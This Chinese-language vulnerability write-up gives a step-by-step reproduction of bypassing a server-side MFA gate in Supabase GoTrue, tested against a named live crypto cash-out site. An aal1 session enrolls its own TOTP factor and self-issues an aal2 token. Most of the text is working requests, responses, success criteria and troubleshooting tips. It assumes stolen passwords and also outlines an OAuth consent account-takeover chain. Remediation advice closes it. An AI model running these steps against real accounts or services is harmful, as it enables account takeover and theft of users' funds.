# Supabase GoTrue：aal1 会话自助 enroll TOTP → 自签 aal2，越过服务端 MFA 门槛

> 实测实例：Supabase ref = `hwpvvwbwtycdfokxmogu`，业务前端 = `https://www.cardcashgo.app`（anon JWT 硬编码在 `assets/client-*.js`）。
> 正文用 `<REF>` / `<FRONTEND_HOST>` 占位，换目标时只换这两个与 ServerFn hash。

## 一、一句话原理

GoTrue 的 TOTP 注册端点 `POST /auth/v1/factors` 只校验「调用者持有一个有效会话」，**不校验该会话是否已达到需要 MFA 的等级（aal2），也不要求任何形式的二次验证**，并且 200 响应体直接把 `totp.secret`（base32 明文）+ `otpauth://` uri + qr_code 回吐给请求者。

于是：

```
口令登录（aal1）→ POST /auth/v1/factors（拿到 secret）→ challenge → verify 用自己算的 code
                → 换回 aal2 token
```

任何**只掌握账号口令**的人都能给自己签发一台「自己的验证器」，业务侧「提现必须 2FA」这一**服务端硬门槛**对持口令者零增益。这不是理论推断：同一 token 重放业务接口时，错误分支从 `mfa_required` 推进到了业务限速分支。

## 二、适用面 / 前置条件

1. 认证后端为 Supabase GoTrue（`/auth/v1/*`），前端 bundle 硬编码 anon JWT（`role=anon`）。
2. 业务方自行按 JWT 的 `aal` claim 对资金/敏感操作做门禁（典型写法：`if (aal !== 'aal2') return {ok:false, reason:'mfa_required'}`）。
3. 攻击者掌握目标账号的 **邮箱 + 口令**（口令复用/喷洒/钓鱼/泄露库），**不需要**目标手机、不需要目标验证器。
4. 目标账号**尚未绑定任何 MFA factor**（首次口令登录那一刻的状态）——已存在 factor 时再 enroll 会 403 `insufficient_aal`。
5. 若业务侧还存在「修改口令 / 改绑邮箱」等自助写面，本条可再接成完整账号接管。

## 三、复现步骤（逐条带判据）

### 0) 取项目地址与 anon key（现取，勿抄死值）

```bash
curl -sk https://<FRONTEND_HOST>/ | grep -oE 'assets/[^"]+\.js' | head -5
curl -sk https://<FRONTEND_HOST>/assets/<chunk>.js \
  | grep -oE 'https://[a-z0-9]+\.supabase\.co|eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9\.[A-Za-z0-9_.-]+' | sort -u
# 更省事：GET https://<FRONTEND_HOST>/.well-known/oauth-protected-resource
#        → authorization_servers 直接给出 https://<REF>.supabase.co/auth/v1
```

判据：JWT 中段 base64url 解码后 `role=anon`、含 `ref=<REF>`。

### 1) 基线：口令换 aal1 token

```http
POST /auth/v1/token?grant_type=password
apikey: <ANON>
Content-Type: application/json

{"email":"<ACCOUNT_EMAIL>","password":"<REDACTED>"}
```

响应 `200 {access_token, refresh_token, expires_in:3600}`。
判据：解码 access_token 中段 → `aal="aal1"`，`amr=[{"method":"password"}]`。

### 2) 基线：证明业务侧是**服务端**按 aal 卡（不是前端 JS）

```http
POST /_serverFn/<64_hex_hash>
Authorization: Bearer <AAL1_TOKEN>
Content-Type: application/json

{"asset":"BTC","to":"<DEST_ADDR>","amount":0.0001,"idempotencyKey":"<uuid4>","confirmed":true}
```

响应：`200 {"result":{"ok":false,"reason":"mfa_required"},"error":"<UNDEFINED>","context":{}}`

判据：服务端返回 `mfa_required` 而不是前端隐藏按钮 ⇒ 是真门槛。
（`_serverFn/<hash>` 随构建轮换：在前端 `assets/*.js` 里搜 `_serverFn` 或提现按钮对应的 fetch 路径现取。）

### 3) 【核心】aal1 会话自助注册 TOTP factor，服务端明文回吐 secret

```http
POST /auth/v1/factors
apikey: <ANON>
Authorization: Bearer <AAL1_TOKEN>
Content-Type: application/json

{"factor_type":"totp","friendly_name":"probe"}
```

响应 `200`：

```json
{"id":"<factor_id>","type":"totp","friendly_name":"probe",
 "totp":{"secret":"<TOTP_SECRET>",
         "uri":"otpauth://totp/...",
         "qr_code":"<?xml ...<svg ...>"}}
```

判据（三条同时成立才算命中）：
- HTTP 200 且 body 含 `totp.secret`（明文 base32）；
- 请求里**没有**任何「现有验证码 / 当前密码 / aal2 会话」字段；
- 用的是同一个 aal1 token，enroll 前后 aal 未变。

### 4) 同一 TCP keep-alive 连接内 challenge → verify，升到 aal2

```http
POST /auth/v1/factors/<factor_id>/challenge
apikey: <ANON>
Authorization: Bearer <AAL1_TOKEN>

{}
```
→ `200 {"id":"<challenge_id>","type":"totp","expires_at":...}`

```http
POST /auth/v1/factors/<factor_id>/verify
apikey: <ANON>
Authorization: Bearer <AAL1_TOKEN>

{"challenge_id":"<challenge_id>","code":"<6位>"}   // code = TOTP(<TOTP_SECRET>, now)
```
→ `200` 返回新 `access_token`。
判据：新 token 解码 `aal="aal2"`，`amr=[{"method":"password",...},{"method":"totp",...}]`。

### 5) 用自造 aal2 token 复打步骤 2：鉴权分支必须推进

```
200 {"result":{"ok":false,"reason":"rate_limited"}}          # 不再是 mfa_required
```

同一 token 打提现预演接口：
```
200 {"result":{"ok":false,"reason":"insufficient_funds","balance":0}}
```

判据：`mfa_required` → 任意**业务分支**（限速 / 余额不足 / 参数错误）即证明服务端采信了自造 aal2，MFA 门被跨越。
反向验证：把同一请求换回 aal1 token，应重新回到 `mfa_required`。

## 四、判据速记

| 观察 | 含义 |
|---|---|
| token 解出 `aal="aal1"`、`amr=[password]` | 只凭口令的基线会话 |
| 业务接口回 `reason:"mfa_required"` | 服务端硬门槛在位（前端 JS 不算） |
| `POST /auth/v1/factors` → 200 且含 `totp.secret` | **核心缺陷**：enroll 无等级/二次验证要求 |
| verify 后 token `aal="aal2"`、amr 含 totp | 自造 aal2 成功 |
| 业务接口从 `mfa_required` 变业务分支 | 门槛被真正跨越（不是状态位幻觉） |
| `403 insufficient_aal` | 账号已有 factor，非首次窗口，本条不可用 |

## 五、失败常见原因（按出现频率）

1. **`mfa_ip_address_mismatch`** —— enroll / challenge / verify 不在同一条 TCP keep-alive 连接上。用 `requests.Session`（连接池复用）或单个 `http.client.HTTPConnection`，别每步新开连接/换出口 IP。
2. **`401 {"message":"Invalid API key"}`** —— 缺 `apikey: <anon JWT>` 头，或 anon key 已随构建轮换。GoTrue 一般要求同时带 `apikey` 与 `Authorization`。
3. **`403 insufficient_aal`** —— 该账号已经绑过 factor。只能在「首次口令登录那一刻」利用；也可先查目标账号是否已有 factor 再决定投入。
4. **业务侧始终 `mfa_required`** —— 应用除 `aal` 外还校验了别的 claim 或服务端状态（例如单独的 mfa_verified 列），需另查。
5. **别在金额/余额上浪费轮次** —— 服务端 `balance` 多为链上实时查询（本实例走 Tatum），改 amount / 传 balance 均无效。

## 六、同源第二面：OAuth DCR + consent 授权码回显（同一 finding 摘要所载）

同一 GoTrue 部署还存在一条需 **1 次受害者交互**的完整账号接管链：

1. 匿名（仅用前端公开 anon key）调 GoTrue OAuth 动态客户端注册，登记一个 `redirect_uris` 指向**验证者自有域**的 public/confidential client；
2. 不带任何用户 Bearer，创建挂在站方域名下的 pending authorization；
3. 诱导处于登录态的受害者点一次 Approve；
4. authorization code 直接出现在 **consent 的 JSON 响应体**的 `redirect_url` 中；
5. 验证者用自己生成的 PKCE verifier 兑换 → 得到受害者本人的 `access_token + id_token + refresh_token`（实测 `sub` 与受害者一致）。

要点：code 不是走 302 外跳，而是**在响应体 JSON 里明文回显**，所以不需要受害者浏览器能访问验证者域名，只要能读那次响应即可。

## 七、修复建议

1. GoTrue：把 factor enroll 纳入 AAL 阶梯——已存在 factor 时 enroll/删除必须先有 aal2；**enroll 响应中的 secret 只能回显给发起注册的会话一次**，且该会话应已通过既有因子验证（Supabase 新版已提供 `insufficient_aal` 保护，但"首次无因子"窗口仍开）。
2. 业务方：不要只信 `aal` claim —— 对资金操作额外要求服务端侧的 MFA 完成时间戳/会话绑定，或要求提现前 N 分钟内有一次 aal2 升级。
3. 业务方：对「首次绑定 MFA」加冷却期（绑定后 24h 内禁止提现），把持口令者自助升级资产的收益窗口掐掉。
4. OAuth 面：关闭匿名 DCR 或限制 `redirect_uris` 白名单；authorization code 只能出现在 302 Location，绝不能进响应体。